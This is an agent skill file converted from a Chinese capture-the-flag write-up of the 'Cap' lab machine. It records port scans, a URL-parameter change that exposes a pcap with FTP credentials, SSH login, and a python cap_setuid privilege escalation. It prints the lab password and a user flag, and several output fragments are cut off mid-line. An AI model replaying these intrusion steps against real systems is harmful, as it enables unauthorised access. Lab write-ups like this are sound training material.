---
id: challenge-cap-9e6c7f
name: Cap
description: 尝试直接访问 注意到右侧导航栏有以下功能点 Dashboard Security Snapshot (5 Second PCAP + Analysis) IP Config Network Status wappalyzer 检测到的技术指纹如下 在 Security Snapshot (5 Second PCAP + Analysis) 页面中，发现其链接为 http://{target_ip}/data/2 尝试将url中的参数换为0之后，得到一个pcap文件，在其中发现FTP登录凭据
category: misc
triggers: [cap, encoding, ctf 11]
tools: [nmap, python]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-33d7ce7374a5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Cap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-33d7ce7374a5.json` (`TECH-285D17748BCA64F6`)
**Source validation:** `imported`

## When to use

- Cap
- encoding
- CTF 11

## Steps

### 1. 资产探测

尝试进行目录爆破 显然没有有价值信息

**Expected:** ┌──(randark ㉿ kali)-[~] └─$ sudo ./tools/fscan-1.8.4/fscan -h {target_ip} ...... start infoscan {target_ip}:21 open {target_ip}:22 open {target_ip}:80 open [*] alive ports len is: 3 start vulscan [*] WebTitle http://{target_ip} code:200 len:19386 title:Security Dashboard ┌──(randark ㉿ kali)-[~] └─$ sudo nmap -vv --min-rate=2000 -A -p- {target_ip} ...... Nmap scan report for bogon ({target_ip}) Host is up, received echo-reply ttl 63 (0.15s latency). Scanned at 2025-03-19 20:24:24 CST for 72s Not 

### 2. Port 80 Web Service

尝试直接访问 注意到右侧导航栏有以下功能点 Dashboard Security Snapshot (5 Second PCAP + Analysis) IP Config Network Status wappalyzer 检测到的技术指纹如下 在 Security Snapshot (5 Second PCAP + Analysis) 页面中，发现其链接为 http://{target_ip}/data/2 尝试将url中的参数换为0之后，得到一个pcap文件，在其中发现FTP登录凭据 Documented artifact: nathan:Buck3tH4TF0RM3!

### 3. Port 21 FTP

尝试使用获得的凭据进行登录

**Expected:** ┌──(randark㉿kali)-[~] └─$ ftp nathan@{target_ip} Connected to {target_ip}. 220 (vsFTPd 3.0.3) 331 Please specify the password. Password: 230 Login successful. Remote system type is UNIX. Using binary mode to transfer files. ftp> ls -lah 229 Entering Extended Passive Mode (|||57378|) 150 Here comes the directory listing. drwxr-xr-x 3 1001 1001 4096 May 27 2021 . drwxr-xr-x 3 0 0 4096 May 23 2021 .. lrwxrwxrwx 1 0 0 9 May 15 2021 .bash_history -> /dev/null -rw-r--r-- 1 1001 1001 220 Feb 25 2020 .b

### 4. FLAG - USER

928f862234737ca80c7ef76a8bdeb8cd └─$ ssh nathan@{target_ip} ...... nathan@cap:~$ whoami nathan ╚ https://book.hacktricks.xyz/linux-hardening/privilege-escalation#open-shell-sessions tmux 3.0a /tmp/tmux-1001 Files with capabilities (limited to 50): /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip /usr/bin/ping = cap_net_raw+ep /usr/bin/traceroute6.iputils = cap_net_raw+ep /usr/bin/mtr-packet = cap_net_raw+ep /usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bi

**Expected:** ## Port 22 SSH 脆弱凭据 使用FTP的凭据也可以登录SSH ... ## 提权至root 上传`linpeass.sh`自动化探测 ... 可以看到`/usr/bin/python3.8`拥有极度敏感的能力`cap_setuid` 尝试加以利用 ... 成功提权至root用户 ## FLAG - ROOT

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
